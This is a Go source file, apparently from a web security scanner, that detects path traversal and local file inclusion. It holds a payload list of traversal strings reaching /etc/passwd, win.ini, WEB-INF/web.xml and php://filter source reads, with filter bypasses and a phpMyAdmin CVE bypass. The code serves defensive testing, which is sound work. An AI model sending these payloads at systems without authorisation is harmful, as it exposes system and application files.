// Package traversal detects path traversal and local file inclusion.
package traversal

import (
	"bytes"
	"context"
	"html"
	"regexp"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/facts"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Check{}) }

const (
	rule       = "inject.path-traversal"
	ruleExists = "inject.path-traversal.exists"
	ruleWrite  = "inject.path-traversal.write"
)

// target is a file every system of a kind has, with a pattern only its
// content matches.
type target struct {
	os, file string
	re       *regexp.Regexp
}

var (
	passwd = target{"unix", "/etc/passwd", regexp.MustCompile(`root:[^:\n]*:0:0:`)}
	// procVersion is the kernel's version, which Linux makes up when it's
	// read: a value that names a file may be one the application writes, and
	// opening this one for writing changes nothing, even as root.
	procVersion = target{"unix", "/proc/version", regexp.MustCompile(`Linux version \d+\.\d+`)}
	winini      = target{"windows", `C:\Windows\win.ini`, inject.WinINI}
	// phpSource is index.php through php://filter, base64-encoded: "<?php".
	phpSource = target{"php", "index.php", regexp.MustCompile(`PD9waHA`)}
	// webXML is a Java application's deployment descriptor, which the
	// servlet container refuses to serve directly.
	webXML = target{"java", "/WEB-INF/web.xml", regexp.MustCompile(`<web-app[\s>]`)}
)

// payload replaces the parameter's value, or with keep follows it.
type payload struct {
	name, value string
	t           target
	keep        bool
}

const depth = 10 // ../ levels: more than any real web root needs

// climb leads out of any directory, to the root.
var climb = strings.Repeat("../", depth)

var payloads = []payload{
	{"relative", strings.Repeat("../", depth) + "etc/passwd", passwd, false},
	{"absolute", "/etc/passwd", passwd, false},
	{"nested-dots", strings.Repeat("....//", depth) + "etc/passwd", passwd, false},
	{"url-encoded", strings.Repeat("..%2f", depth) + "etc%2fpasswd", passwd, false},
	{"null-byte", strings.Repeat("../", depth) + "etc/passwd\x00.png", passwd, false},
	{"file-uri", "file:///etc/passwd", passwd, false},
	{"windows-relative", strings.Repeat(`..\`, depth) + `windows\win.ini`, winini, false},
	{"windows-forward", strings.Repeat("../", depth) + "windows/win.ini", winini, false},
	{"windows-absolute", `C:\Windows\win.ini`, winini, false},
	{"php-filter", "php://filter/convert.base64-encode/resource=index", phpSource, false},
	// The value itself, then a query's ? and the climb: an allow list that
	// checks only what comes before a ? (phpMyAdmin's target=,
	// CVE-2018-12613) passes it, and the include resolves the ../ from
	// there. The ? as sent, and encoded once for an app that decodes the
	// value again.
	{"allowed-page-query", "?/" + strings.Repeat("../", depth) + "etc/passwd", passwd, true},
	{"allowed-page-encoded-query", "%3f/" + strings.Repeat("../", depth) + "etc/passwd", passwd, true},
	// A Java application reads files within itself (getResourceAsStream,
	// getRealPath), where climbing above its root fails: the depth to
	// WEB-INF must be exact, so each is tried.
	{"java-root", "/WEB-INF/web.xml", webXML, false},
	{"java-root-relative", "WEB-INF/web.xml", webXML, false},
	{"java-relative-1", "../WEB-INF/web.xml", webXML, false},
	{"java-relative-2", "../../WEB-INF/web.xml", webXML, false},
	{"java-relative-3", "../../../WEB-INF/web.xml", webXML, false},
	{"java-relative-4", "../../../../WEB-INF/web.xml", webXML, false},
}

// Check tests each injection point for path traversal: values that name a
// file every system has (/proc/version, /etc/passwd, win.ini) by relative and absolute
// paths, with common filter bypasses (nested dots, encoded slashes, a null
// byte), and PHP's php://filter; on Java sites, the application's
// /WEB-INF/web.xml, from its root and one to four directories below it. A
// finding needs the file's content in the response, which the response to
// the original value does not have. An input whose answer only tells whether
// a file is there, or that creates the file it names, has findings of its
// own. /etc/passwd isn't named where the application may write the file.
type Check struct{}

func (Check) Meta() engine.Meta {
	return engine.Meta{
		ID:   "inject.path-traversal",
		Name: "Path traversal",
		Description: "Injects relative and absolute paths to /proc/version, /etc/passwd, and win.ini (with filter bypasses), " +
			"php://filter, and on Java sites /WEB-INF/web.xml, and reports parameters whose responses contain the file, or " +
			"tell whether a file outside the application's directory exists.",
		Phase:         engine.PhaseActive,
		Priority:      1,
		Intrusiveness: engine.Safe,
		Escalates: []engine.Escalation{engine.FormsEscalation, {Level: engine.Intrusive,
			Adds: "Where the application creates the file a parameter names, creates empty files with random names in /tmp through ../."}},
		Tags:  []string{"injection", "traversal"},
		Rules: []string{rule, ruleExists, ruleWrite},
	}
}

func (Check) Run(ctx context.Context, env *engine.Env) error {
	skip := map[string]bool{}
	profile := stack.Of(env)
	for _, os := range []string{"unix", "windows"} {
		if ex, why := profile.Excludes(stack.OS, os); ex {
			skip[os] = true
			env.Note("skipped " + os + " path payloads, which cannot apply to this stack: " + why + "; --stack off sends them")
		}
	}
	if ex, _ := profile.Excludes(stack.Language, "php"); ex {
		skip["php"] = true
	}
	// Only where Java shows: six requests a parameter elsewhere for nothing.
	if !profile.Shows(stack.Language, "java") {
		skip["java"] = true
	}
	short := facts.Shorten(env)
	for ctx, p := range facts.EachPoint(ctx, env) {
		if err := ctx.Err(); err != nil {
			return err
		}
		if !env.AllowsPoint(p) {
			continue
		}
		// An input holding a file or a path, by its value or its name, gets
		// every payload; another (?item=lamp) may still end up in a file's
		// name, and gets one path and its control. A number can't be one, and
		// an address that refuses every value shows nothing.
		full := inject.LooksLikePath(p)
		if !full && (skip["unix"] || number.MatchString(p.Value) || short.Is(ctx, p)) {
			continue
		}
		if f := test(ctx, env, p, skip, full); f != nil {
			env.Emit(*f)
		}
	}
	return nil
}

var number = regexp.MustCompile(`^-?\d+$`)

// tester sends one input's values.
type tester struct {
	ctx context.Context
	env *engine.Env
	p   inject.Point
}

func (t tester) send(value string) *httpx.Exchange {
	req, err := t.p.Build(t.ctx, value, inject.Replace)
	if err != nil {
		return nil
	}
	ex, err := t.env.HTTP.Do(req)
	if err != nil {
		return nil
	}
	return ex
}

// find returns the file's content in the response: as sent, or written as
// HTML entities (OWASP's encoders write ":" as &#x3a;).
func (t target) find(body []byte) []byte {
	if m := t.re.Find(body); m != nil || !bytes.Contains(body, []byte("&#")) {
		return m
	}
	return t.re.Find([]byte(html.UnescapeString(string(body))))
}

// plain is ex with its body's HTML entities decoded, so that the value is
// found in it however the page wrote it.
func plain(ex *httpx.Exchange) *httpx.Exchange {
	if ex == nil || !bytes.Contains(ex.Body, []byte("&")) {
		return ex
	}
	c := *ex
	c.Body = []byte(html.UnescapeString(string(ex.Body)))
	return &c
}

func newFinding(p inject.Point, id string, conf finding.Confidence, ex *httpx.Exchange, value, highlight string, data map[string]string) *finding.Finding {
	ev := ex.Evidence()
	ev.Payload, ev.Highlight, ev.Data = value, highlight, data
	return &finding.Finding{
		RuleID: id, Confidence: conf,
		Location: finding.Location{URL: p.URL.String(), Method: p.Method, Parameter: p.Name, ParameterIn: string(p.Location)},
		Evidence: ev,
	}
}

func test(ctx context.Context, env *engine.Env, p inject.Point, skip map[string]bool, full bool) *finding.Finding {
	t := tester{ctx, env, p}
	req, err := p.Baseline(ctx)
	if err != nil {
		return nil
	}
	base, err := env.HTTP.Do(req)
	if err != nil {
		return nil
	}
	resolves, writes := false, false
	if !skip["unix"] {
		value := climb + "proc/version"
		ex := t.send(value)
		if ex == nil {
			return nil
		}
		if m := procVersion.find(ex.Body); m != nil && procVersion.find(base.Body) == nil {
			return newFinding(p, rule, finding.ConfidenceCertain, ex, value, string(m), map[string]string{"technique": "relative", "file": "/proc/version"})
		}
		exists := t.exists(ex)
		if !full && exists == nil {
			// The path to a file there and to one that isn't were answered
			// alike: writing is the only thing left it could do.
			f, _ := t.written()
			return f
		}
		// Before a file that matters is named: does the value name a file
		// the application creates? As root, opening /etc/passwd for writing
		// empties it.
		var f *finding.Finding
		if f, writes = t.written(); f != nil {
			return f
		}
		if resolves = exists != nil; resolves && writes {
			return exists
		}
		if f := t.contents(base, skip, writes || (!p.Idempotent() && !resolves)); f != nil {
			return f
		}
		return exists
	}
	return t.contents(base, skip, false)
}

// contents looks for a known file's content in the responses to the
// payloads that name it. With careful set, the value may name a file the
// application writes: /proc/version takes /etc/passwd's place.
func (t tester) contents(base *httpx.Exchange, skip map[string]bool, careful bool) *finding.Finding {
	p := t.p
	for _, pl := range payloads {
		if skip[pl.t.os] {
			continue
		}
		if careful && pl.t.file == passwd.file {
			if pl.name == "relative" {
				continue // sent already
			}
			pl.t = procVersion
			pl.value = strings.NewReplacer("etc/passwd", "proc/version", "etc%2fpasswd", "proc%2fversion").Replace(pl.value)
		}
		if pl.t.find(base.Body) != nil {
			continue // the file's content is there anyway
		}
		value := pl.value
		if pl.keep {
			if p.Value == "" {
				continue
			}
			value = p.Value + pl.value
		}
		req, err := p.Build(t.ctx, value, inject.Replace)
		if err != nil {
			continue
		}
		if pl.t.file == webXML.file && p.Location == inject.LocQuery {
			// Slashes as written: the application decodes the parameter
			// either way, but a Tomcat RewriteValve copying the raw query
			// into the path would read "..%2F" as CVE-2025-55752 (which
			// apps.tomcat.rewrite reports) and refuses "../".
			req.URL.RawQuery = strings.ReplaceAll(req.URL.RawQuery, "%2F", "/")
		}
		ex, err := t.env.HTTP.Do(req)
		if err != nil {
			continue
		}
		if m := pl.t.find(ex.Body); m != nil {
			return newFinding(p, rule, finding.ConfidenceCertain, ex, value, string(m), map[string]string{"technique": pl.name, "file": pl.t.file})
		}
	}
	return nil
}

// differ sends two values and reports whether the answers differ in more
// than the values, with a comparer that knows what changes by itself.
func (t tester) differ(a, b *httpx.Exchange, av, bv string) (*inject.Comparer, bool) {
	if a == nil || b == nil {
		return nil, false
	}
	pa, pb := plain(a), plain(b)
	if inject.NewComparer(pa, pa).Same(pa, pb, av, bv) {
		return nil, false
	}
	again := plain(t.send(av))
	if again == nil {
		return nil, false
	}
	cmp := inject.NewComparer(pa, again, av)
	if !cmp.Same(pa, again, av) || cmp.Same(pa, pb, av, bv) {
		return nil, false
	}
	return cmp, true
}

// exists reports an input whose answer tells whether a file outside the
// application's directory is there, though not what's in it: two files of
// /proc are answered alike, two misspelled names alike and otherwise, and
// the real name without the climb as a missing one is. there is the answer
// to the path to /proc/version.
func (t tester) exists(there *httpx.Exchange) *finding.Finding {
	real1, fake1 := climb+"proc/version", climb+"proc/versiom"
	gone := t.send(fake1)
	cmp, ok := t.differ(there, gone, real1, fake1)
	if !ok || (there.Response.StatusCode >= 400 && gone.Response.StatusCode < 400) {
		return nil // the same, or the real name refused by a filter
	}
	same := func(ex *httpx.Exchange, value string, as *httpx.Exchange, asValue string) bool {
		ex = plain(ex)
		return ex != nil && ex.Response.StatusCode == as.Response.StatusCode && cmp.Same(ex, plain(as), value, asValue)
	}
	real2, fake2, inside := climb+"proc/uptime", climb+"proc/uptimf", "proc/version"
	ex2 := t.send(real2)
	if !same(ex2, real2, there, real1) || !same(t.send(fake2), fake2, gone, fake1) || !same(t.send(inside), inside, gone, fake1) {
		return nil
	}
	f := newFinding(t.p, ruleExists, finding.ConfidenceFirm, there, real1, "", map[string]string{"technique": "existence", "file": "/proc/version",
		"shown": "the paths to /proc/version and /proc/uptime were answered one way, and to /proc/versiom and /proc/uptimf, which " +
			"don't exist, another; without the ../ they were answered as missing: the application looks for the file outside its directory"})
	f.Evidence.Related = append(f.Evidence.Related, gone.Exchange("The same path to a file that doesn't exist"),
		ex2.Exchange("Another file that exists"))
	return f
}

// written tells whether the value may name a file the application creates:
// a new name in its directory is answered otherwise than one in a directory
// that doesn't exist, which can't be created (reading, neither is there).
// At the intrusive level it then tries the same in /tmp, reached through
// ../: the finding, which leaves an empty file with a random name there.
func (t tester) written() (*finding.Finding, bool) {
	name := func() string { return "yw" + strings.ToLower(inject.Letters(10)) }
	// pair compares two names that could be made with two that couldn't.
	pair := func(can, cannot, cannot2 string) (made, not *httpx.Exchange, value string, ok bool) {
		a, b := can+name(), cannot+name()
		made, not = t.send(a), t.send(b)
		cmp, ok := t.differ(made, not, a, b)
		if !ok {
			return nil, nil, "", false
		}
		a2, b2 := can+name(), cannot2+name()
		m2, n2 := plain(t.send(a2)), plain(t.send(b2))
		ok = m2 != nil && n2 != nil && cmp.Same(plain(made), m2, a, a2) && cmp.Same(plain(not), n2, b, b2)
		return made, not, a, ok
	}
	if _, _, _, ok := pair("", name()+"/", name()+"/"); !ok {
		return nil, false
	}
	if !t.env.Allows(engine.Intrusive) {
		return nil, true
	}
	// The same shape, a letter off, then a directory of another name: a
	// page that shows the path's parts would answer those two apart.
	made, not, a, ok := pair(climb+"tmp/", climb+"tmq/", climb+name()+"/")
	if !ok || (made.Response.StatusCode >= 400 && not.Response.StatusCode < 400) {
		return nil, true
	}
	f := newFinding(t.p, ruleWrite, finding.ConfidenceFirm, made, a, "", map[string]string{"technique": "write", "file": strings.TrimPrefix(a, climb+"tmp/"),
		"shown": "a new name in /tmp, reached through ../, was answered as one in the application's own directory is, and a name in a directory " +
			"that doesn't exist otherwise, twice: the application opens the file for writing, and made it there",
		"left": "/tmp/" + strings.TrimPrefix(a, climb+"tmp/") + " and up to two more files named yw and ten letters"})
	f.Evidence.Related = append(f.Evidence.Related, not.Exchange("A name in a directory that doesn't exist"))
	return f, true
}
